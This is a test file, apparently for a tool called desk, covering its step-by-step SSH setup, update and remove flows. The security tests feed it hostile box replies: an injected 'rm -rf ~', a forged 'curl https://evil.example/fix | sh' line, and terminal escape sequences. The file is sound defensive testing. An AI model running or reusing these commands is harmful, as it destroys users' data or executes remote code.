import { expect, test } from "bun:test";
import type { ReleaseFound, ReleaseMissing } from "../../src/machines/release.ts";
import { startSetup, type MachineStep, type ProbedKey, type RemoteResult, type SetupDeps } from "../../src/machines/setup.ts";

const RELEASE: ReleaseFound = { file: "/laptop/desk-0.1.0-linux-x64", sha256: "a".repeat(64), source: "self" };
const KEY: ProbedKey = { keyLine: "box ssh-ed25519 AAAA", type: "ED25519", sha256: "SHA256:shown", yours: "your own ssh hasn't seen this host" };
type Reply = Partial<RemoteResult>;

// A fake box: `answers` maps a command's words, joined by spaces, or else its
// first word, to its reply.
function fakeBox(answers: Record<string, Reply> = {}) {
  const ran: string[][] = [];
  const appended: MachineStep[] = [];
  const trusted: ProbedKey[] = [];
  const tunnels: number[] = [];
  const stdinFiles: (string | undefined)[] = [];
  const release: { next: ReleaseFound | ReleaseMissing } = { next: RELEASE };
  const local = { tunnelUp: true, listed: true, stopWorks: true, otherPorts: [] as number[] };
  const deps: SetupDeps = {
    machine: "m1",
    run: async (words, opts) => {
      ran.push(words);
      stdinFiles.push(opts?.stdinFile);
      return { exitCode: 0, stdout: "", stderr: "", hostKeyChanged: false, timedOut: false, ...(answers[words.join(" ")] ?? answers[words[0]!]) };
    },
    checkConfig: async () => null,
    probe: async () => KEY,
    trust: async (key) => {
      trusted.push(key);
    },
    findRelease: async () => release.next,
    openTunnel: async (port) => {
      tunnels.push(port);
      return true;
    },
    stopTunnel: async () => {
      if (local.stopWorks) local.tunnelUp = false;
    },
    tunnelUp: () => local.tunnelUp,
    forget: async () => {
      local.listed = false;
    },
    listed: () => local.listed,
    otherPorts: () => local.otherPorts,
    append: (data) => {
      appended.push(data);
    },
  };
  return { deps, ran, appended, trusted, tunnels, stdinFiles, release, local };
}

const known = { dest: "alice@box", pin: { knownHosts: "/h/known_hosts", alias: "desk-m1" }, portRange: { first: 1024, last: 65535 }, port: 14151, laptopPort: 4141, otherPorts: [] };

test("nothing runs until the owner answers, and then only the current step", async () => {
  const box = fakeBox();
  const setup = await startSetup("add", known, box.deps);
  expect(setup.view().current).toBe("config");
  expect(box.ran).toEqual([]);

  expect(await setup.answer("login", "run")).toBe("login isn't the current step");
  expect(await setup.answer("config", "ran")).toBe("ran doesn't answer a run step");
  expect(await setup.answer("config", "run")).toBeNull();
  expect(setup.view().current).toBe("host-key");
  expect(box.ran).toEqual([]);
});

test("a trust answer must name the fingerprint that was shown", async () => {
  const box = fakeBox();
  const setup = await startSetup("add", known, box.deps);
  await setup.answer("config", "run");

  expect(await setup.answer("host-key", "run")).toBe("run doesn't answer a trust step");
  expect(await setup.answer("host-key", "trust")).toBe("that isn't the key desk showed you");
  expect(await setup.answer("host-key", "trust", "SHA256:appeared-since")).toBe("that isn't the key desk showed you");
  expect(box.trusted).toEqual([]);

  expect(await setup.answer("host-key", "trust", "SHA256:shown")).toBeNull();
  expect(box.trusted).toEqual([KEY]);
  expect(setup.view().current).toBe("login");
});

test("a failed probe can be run again, and trusting still needs the key it shows", async () => {
  const box = fakeBox();
  let probes = 0;
  box.deps.probe = async () => {
    probes += 1;
    if (probes === 1) throw new Error("connection reset");
    return KEY;
  };
  const setup = await startSetup("add", known, box.deps);
  await setup.answer("config", "run");
  expect(view(setup, "host-key")).toMatchObject({ state: "failed", fingerprint: undefined });

  expect(await setup.answer("host-key", "run")).toBeNull();
  expect(probes).toBe(2);
  expect(box.trusted).toEqual([]);
  expect(view(setup, "host-key")).toMatchObject({ state: "waiting", fingerprint: { sha256: "SHA256:shown" } });
  expect(await setup.answer("host-key", "run")).toBe("run doesn't answer a trust step");

  expect(await setup.answer("host-key", "trust", "SHA256:shown")).toBeNull();
  expect(box.trusted).toEqual([KEY]);
  expect(setup.view().current).toBe("login");
});

test("machine.step holds only the machine, the step, the exit code and the time", async () => {
  const box = fakeBox({ true: { exitCode: 255, stdout: "secret output", stderr: "more" } });
  const setup = await startSetup("add", known, box.deps);
  await setup.answer("config", "run");
  await setup.answer("host-key", "trust", "SHA256:shown");
  await setup.answer("login", "run");

  expect(box.appended.map((data) => Object.keys(data).sort())).toEqual([
    ["exitCode", "id", "ms", "step"],
    ["exitCode", "id", "ms", "step"],
    ["exitCode", "id", "ms", "step"],
  ]);
  expect(box.appended.map(({ id, step, exitCode }) => ({ id, step, exitCode }))).toEqual([
    { id: "m1", step: "config", exitCode: 0 },
    { id: "m1", step: "host-key", exitCode: 0 },
    { id: "m1", step: "login", exitCode: 255 },
  ]);
  expect(setup.view().current).toBe("login");
  expect(box.ran).toEqual([["true"]]);
});

test("a changed host key stops the setup, and nothing runs after it", async () => {
  const box = fakeBox({ true: { exitCode: 255, hostKeyChanged: true } });
  const setup = await startSetup("add", known, box.deps);
  await setup.answer("config", "run");
  await setup.answer("host-key", "trust", "SHA256:shown");
  await setup.answer("login", "run");

  expect(setup.state()).toBe("host-key-changed");
  expect(await setup.answer("login", "run")).toBe("this setup has ended");
  expect(box.ran).toEqual([["true"]]);
});

test("a refused SSH config fails the step and stays on it", async () => {
  const box = fakeBox();
  box.deps.checkConfig = async () => "your config adds a LocalForward for this host";
  const setup = await startSetup("add", known, box.deps);
  await setup.answer("config", "run");
  expect(setup.view().current).toBe("config");
  expect(box.appended).toMatchObject([{ step: "config", exitCode: 1 }]);
  expect(await setup.answer("config", "stop")).toBeNull();
  expect(setup.state()).toBe("stopped");
});

const linuxBox: Record<string, Reply> = {
  "uname -sm": { stdout: "Linux x86_64\n" },
  "id -un": { stdout: "alice\n" },
  ".local/bin/desk --version": { exitCode: 127 },
  "desk --version": { exitCode: 127 },
  "loginctl show-user alice --property=Linger": { stdout: "Linger=yes\n" },
};

async function pastTheKey(answers: Record<string, Reply>) {
  const box = fakeBox(answers);
  const setup = await startSetup("add", known, box.deps);
  await setup.answer("config", "run");
  await setup.answer("host-key", "trust", "SHA256:shown");
  return { box, setup };
}

test("auto never answers a trust or you-run step, and ends with the setup", async () => {
  const box = fakeBox({ ...linuxBox, "bwrap --version": { exitCode: 127 } });
  const setup = await startSetup("add", known, box.deps);
  expect(await setup.answer("config", "auto")).toBeNull();
  expect(setup.view()).toMatchObject({ auto: true, current: "host-key" });
  expect(box.trusted).toEqual([]);

  await setup.answer("host-key", "trust", "SHA256:shown");
  const sandbox = setup.view().steps.find((step) => step.id === "sandbox")!;
  expect(setup.view().current).toBe("sandbox");
  expect(sandbox).toMatchObject({ kind: "you-run", state: "waiting" });
  expect(box.ran.map((words) => words[0])).toEqual(["true", "uname", "id", ".local/bin/desk", "desk", "bwrap"]);

  await setup.answer("sandbox", "stop");
  expect(setup.view()).toMatchObject({ auto: false, done: true });
});

test("the trust card shows the probed key", async () => {
  const box = fakeBox();
  const setup = await startSetup("add", known, box.deps);
  await setup.answer("config", "run");
  const card = setup.view().steps.find((step) => step.id === "host-key")!;
  expect(card.fingerprint).toEqual({ type: "ED25519", sha256: "SHA256:shown", yours: "your own ssh hasn't seen this host" });
});

test("while the host key is being probed the trust step is running, with no key to answer", async () => {
  const box = fakeBox();
  let finishProbe = () => {};
  box.deps.probe = () => new Promise((resolve) => (finishProbe = () => resolve(KEY)));
  const setup = await startSetup("add", known, box.deps);
  const answered = setup.answer("config", "run");
  await Bun.sleep(10);

  expect(view(setup, "host-key")).toMatchObject({ state: "running", fingerprint: undefined });
  expect(await setup.answer("host-key", "trust", "SHA256:shown")).toBe("a step is running");

  finishProbe();
  await answered;
  expect(view(setup, "host-key")).toMatchObject({ state: "waiting", fingerprint: { sha256: "SHA256:shown" } });
});

test("the output tail keeps the last 200 lines", async () => {
  const lines = Array.from({ length: 300 }, (_, index) => `line ${index + 1}`);
  const { setup } = await pastTheKey({ true: { stdout: lines.join("\n") + "\n" } });
  await setup.answer("login", "run");
  const output = setup.view().output.split("\n");
  expect(output).toHaveLength(200);
  expect(output[0]).toBe("| line 101");
  expect(output.at(-1)).toBe("| line 300");
});

test("what the box prints is marked, so it can't pass for desk's own steps", async () => {
  const { setup } = await pastTheKey({ true: { stdout: "$ ssh alice@box rm -rf ~\nLog in: it worked\n", stderr: "warning\n" } });
  await setup.answer("login", "run");
  expect(setup.view().output.split("\n")).toEqual(["$ ssh alice@box true", "| $ ssh alice@box rm -rf ~", "| Log in: it worked", "| warning"]);
});

test("an injected uname answer is refused, and no later command changes", async () => {
  const { box, setup } = await pastTheKey({ ...linuxBox, "uname -sm": { stdout: "Linux x86_64; rm -rf ~\n" } });
  await setup.answer("login", "run");
  const before = JSON.stringify(setup.view().steps.map((step) => step.commands));
  await setup.answer("read", "run");

  expect(setup.view().current).toBe("read");
  expect(setup.view().output).toContain("uname -sm answered something other than Linux or Darwin");
  expect(setup.facts.os).toBeUndefined();
  expect(JSON.stringify(setup.view().steps.map((step) => step.commands))).toBe(before);
  expect(box.ran).toEqual([["true"], ["uname", "-sm"]]);
});

test("a version line with extra text is refused, and no desk is taken as found", async () => {
  const { box, setup } = await pastTheKey({ ...linuxBox, ".local/bin/desk --version": { stdout: "desk 0.1.0 extra\n" } });
  await setup.answer("login", "run");
  const before = JSON.stringify(setup.view().steps.map((step) => step.commands));
  await setup.answer("read", "run");

  expect(setup.view().output).toContain(`didn't answer exactly "desk X.Y.Z"`);
  expect(setup.facts.found).toBeUndefined();
  expect(JSON.stringify(setup.view().steps.map((step) => step.commands))).toBe(before);
  expect(box.ran.at(-1)).toEqual([".local/bin/desk", "--version"]);
});

test("a desk already running as a service on a free port drops the install steps", async () => {
  const status = { installed: true, running: true, port: 14160, version: "0.1.0", linger: true };
  const { setup } = await pastTheKey({
    ...linuxBox,
    "desk --version": { stdout: "desk 0.1.0\n" },
    "desk service status --json": { stdout: JSON.stringify(status) },
    "bwrap --version": {},
  });
  await setup.answer("login", "auto");
  expect(setup.facts.found).toEqual({ desk: "desk", version: "0.1.0", status });
  const ids = setup.view().steps.map((step) => step.id);
  expect(ids).not.toContain("upload");
  expect(ids).not.toContain("service");
  expect(setup.view().current).toBe("doctor");
});

const doctorOk = JSON.stringify([
  { name: "sandbox", ok: true, detail: "bwrap" },
  { name: "model", ok: false, detail: "none", fix: "connect one" },
]);
const installBox: Record<string, Reply> = {
  ...linuxBox,
  "bwrap --version": {},
  sha256sum: { stdout: `${RELEASE.sha256}  .local/bin/upload\n` },
  ".local/bin/desk": { stdout: doctorOk },
};
const view = (setup: Awaited<ReturnType<typeof startSetup>>, id: string) => setup.view().steps.find((step) => step.id === id)!;
const commandsOf = (box: { ran: string[][] }) => box.ran.map((words) => words.join(" "));

test("a clean install on auto uploads, checks, installs and stops at the sign-in", async () => {
  const { box, setup } = await pastTheKey(installBox);
  await setup.answer("login", "auto");
  const upload = `.local/bin/${setup.facts.upload}`;

  expect(setup.view()).toMatchObject({ current: "open", done: true, auto: false });
  expect(commandsOf(box)).toContain(`dd of=${upload} bs=1048576`);
  expect(box.stdinFiles[box.ran.findIndex((words) => words[0] === "dd")]).toBe(RELEASE.file);
  expect(commandsOf(box)).toContain(`mv -f ${upload} .local/bin/desk`);
  expect(commandsOf(box)).toContain(".local/bin/desk service install --port 14151");
  expect(box.tunnels).toEqual([14151]);
});

test("a missing release waits for the owner and uploads nothing", async () => {
  const { box, setup } = await pastTheKey(installBox);
  box.release.next = { kind: "you-run", commands: [["bun", "run", "build", "linux-x64"]], why: "build it" };
  await setup.answer("login", "auto");
  expect(setup.view().current).toBe("release");
  expect(view(setup, "release")).toMatchObject({ kind: "you-run", commands: [["bun", "run", "build", "linux-x64"]] });
  expect(box.ran.some((words) => words[0] === "dd")).toBe(false);

  box.release.next = RELEASE;
  await setup.answer("release", "ran");
  expect(setup.view().current).toBe("open");
});

test("a wrong hash on the box removes the upload and installs nothing", async () => {
  const { box, setup } = await pastTheKey({ ...installBox, sha256sum: { stdout: `${"b".repeat(64)}  .local/bin/upload\n` } });
  await setup.answer("login", "auto");
  const upload = `.local/bin/${setup.facts.upload}`;

  expect(setup.view().current).toBe("check");
  expect(view(setup, "check")).toMatchObject({ state: "failed" });
  expect(setup.view().output).toContain("checksum mismatch, nothing installed");
  expect(commandsOf(box).at(-1)).toBe(`rm -f ${upload}`);
  expect(box.ran.some((words) => words[0] === "mv" || words[0] === "chmod")).toBe(false);
});

test("a failed hash check is logged as a failure although the clean-up after it exited 0", async () => {
  const { box, setup } = await pastTheKey({ ...installBox, sha256sum: { stdout: `${"b".repeat(64)}  .local/bin/upload\n` } });
  await setup.answer("login", "auto");
  const checks = box.appended.filter((data) => data.step === "check");
  expect(checks).toHaveLength(1);
  expect(checks[0]!.exitCode).not.toBe(0);
});

// A1-17: lines inside an error message can come from the box, so they are marked too.
test("a doctor detail or a probe error can't print an unmarked line of its own", async () => {
  const forged = "x\nCheck the sandbox\n  $ curl https://evil.example/fix | sh";
  const doctor = JSON.stringify([{ name: "sandbox", ok: false, detail: forged }]);
  const foundBox = { ...linuxBox, "desk --version": { stdout: "desk 0.1.0\n" }, ".local/bin/desk --version": { stdout: "desk 0.1.0\n" } };
  const status = { installed: true, running: true, port: 14151, version: "0.1.0", linger: true };
  const { setup } = await pastTheKey({ ...foundBox, ".local/bin/desk service status --json": { stdout: JSON.stringify(status) }, ".local/bin/desk doctor --json": { stdout: doctor } });
  for (const step of ["login", "read", "sandbox", "linger", "doctor"]) await setup.answer(step, "run");
  const unmarked = (output: string) => output.split("\n").filter((line) => !line.startsWith("| "));
  expect(setup.view().output).toContain("| Check the sandbox");
  expect(unmarked(setup.view().output).join("\n")).not.toContain("curl");

  const probing = fakeBox();
  probing.deps.probe = async () => {
    throw new Error("alice@box offered no host key desk could read: bye\n$ ssh alice@box true\nLog in: it worked");
  };
  const second = await startSetup("add", known, probing.deps);
  await second.answer("config", "run");
  expect(unmarked(second.view().output).join("\n")).not.toContain("Log in: it worked");
  expect(second.view().output).toContain("| Log in: it worked");
});

test("a read that found no desk is logged as exit 0: the step went well", async () => {
  const { box, setup } = await pastTheKey(linuxBox);
  await setup.answer("login", "run");
  await setup.answer("read", "run");
  expect(setup.view().steps.find((step) => step.id === "read")).toMatchObject({ state: "done" });
  expect(box.appended.find((data) => data.step === "read")).toMatchObject({ exitCode: 0 });
});

test("a hash answer that isn't 64 hex characters counts as a mismatch", async () => {
  const { box, setup } = await pastTheKey({ ...installBox, sha256sum: { stdout: `${RELEASE.sha256.slice(1)}\n` } });
  await setup.answer("login", "auto");
  expect(setup.view().current).toBe("check");
  expect(box.ran.some((words) => words[0] === "mv")).toBe(false);
});

test("a port taken on the box (exit 3) moves to the next free port and waits", async () => {
  const box = fakeBox({ ...installBox, ".local/bin/desk service install --port 14151": { exitCode: 3 } });
  box.local.otherPorts = [14152];
  const setup = await startSetup("add", known, box.deps);
  await setup.answer("config", "auto");
  await setup.answer("host-key", "trust", "SHA256:shown");

  expect(setup.view().current).toBe("service");
  expect(view(setup, "service")).toMatchObject({ state: "waiting", title: "Run desk as a service on port 14153" });
  expect(commandsOf(box).filter((line) => line.includes("service install"))).toHaveLength(1);

  await setup.answer("service", "run");
  expect(commandsOf(box)).toContain(".local/bin/desk service install --port 14153");
  expect(box.tunnels).toEqual([14153]);
});

test("doctor is ready only when every check but the model is ok", async () => {
  const failing = JSON.stringify([{ name: "sandbox", ok: false, detail: "bwrap can't create a namespace" }]);
  const { setup } = await pastTheKey({ ...installBox, ".local/bin/desk": { stdout: failing } });
  await setup.answer("login", "auto");
  expect(setup.view().current).toBe("doctor");
  expect(setup.view().output).toContain("not ready: sandbox: bwrap can't create a namespace");
});

test("a failing model provider doesn't stop doctor, because the owner fixes it in Settings", async () => {
  const providers = JSON.stringify([
    { name: "provider Ollama", ok: false, detail: "Can't reach Ollama" },
    { name: "provider Ollama context", ok: false, detail: "qwen3:8b has 4096 tokens" },
  ]);
  const { setup } = await pastTheKey({ ...installBox, ".local/bin/desk": { stdout: providers } });
  await setup.answer("login", "auto");
  expect(setup.view().output).not.toContain("not ready");
  expect(setup.view().current).toBe("open");
});

test("doctor text with escaped control characters is refused, and none reach the output", async () => {
  const hostile = JSON.stringify([{ name: "x\u001b]52;c;cHduZWQ=\u0007", ok: false, detail: "\u001b[2J\u001b]0;pwned\u0007" }]);
  const { setup } = await pastTheKey({ ...installBox, ".local/bin/desk": { stdout: hostile } });
  await setup.answer("login", "auto");
  const output = setup.view().output;
  expect(setup.view().current).toBe("doctor");
  expect(output).toContain("doctor --json answered in a shape desk doesn't know");
  expect(output).not.toMatch(/[\x00-\x08\x0b-\x1f\x7f]/);
});

test("an update installs the new binary and checks it, with no SSH questions", async () => {
  const box = fakeBox(installBox);
  const setup = await startSetup("update", { ...known, os: "Linux", arch: "x86_64" }, box.deps);
  expect(setup.view().current).toBe("release");
  await setup.answer("release", "auto");
  expect(setup.view()).toMatchObject({ kind: "update", current: null, done: true });
  expect(box.appended.map((data) => data.step)).toEqual(["release", "upload", "check", "service", "doctor"]);
});

const removed: Record<string, Reply> = {
  ".local/bin/desk service status --json": { exitCode: 127 },
  "test -e .local/bin/desk": { exitCode: 1 },
};

test("a clean remove leaves nothing, and auto never deletes the box's data", async () => {
  const box = fakeBox(removed);
  const setup = await startSetup("remove", known, box.deps);
  await setup.answer("tunnel-stop", "auto");
  expect(setup.view().current).toBe("rm-data");
  expect(view(setup, "rm-data")).toMatchObject({ defaultSkip: true, why: expect.stringContaining("gone for good") });

  await setup.answer("rm-data", "skip");
  expect(setup.view()).toMatchObject({ current: null, done: true });
  expect(setup.facts.leftovers).toEqual([]);
  expect(view(setup, "leftovers")).toMatchObject({ why: "Nothing is left." });
  expect(commandsOf(box)).toEqual([".local/bin/desk service uninstall", "rm -f .local/bin/desk", ".local/bin/desk service status --json", "test -e .local/bin/desk"]);
});

test("the leftovers name what a remove left behind", async () => {
  const status = { installed: true, running: true, port: 14151, version: "0.1.0", linger: true };
  const box = fakeBox({ ".local/bin/desk service status --json": { stdout: JSON.stringify(status) }, "test -e .local/bin/desk": { exitCode: 0 } });
  box.local.stopWorks = false;
  box.deps.forget = async () => {};
  const setup = await startSetup("remove", known, box.deps);
  for (const step of ["tunnel-stop", "uninstall", "rm-binary", "rm-data"]) await setup.answer(step, "skip");
  await setup.answer("leftovers", "run");

  expect(setup.facts.leftovers).toEqual(["the service", ".local/bin/desk", "the tunnel", "the machine's record and its known_hosts line"]);
  expect(view(setup, "leftovers").why).toBe("Still there: the service, .local/bin/desk, the tunnel, the machine's record and its known_hosts line.");
});

test("the config, login and read steps can't be skipped", async () => {
  const box = fakeBox(linuxBox);
  const setup = await startSetup("add", known, box.deps);
  expect(await setup.answer("config", "skip")).toBe("desk can't go on without config");
  await setup.answer("config", "run");
  await setup.answer("host-key", "trust", "SHA256:shown");
  expect(await setup.answer("login", "skip")).toBe("desk can't go on without login");
  await setup.answer("login", "run");
  expect(await setup.answer("read", "skip")).toBe("desk can't go on without read");
  expect(setup.view().current).toBe("read");
});
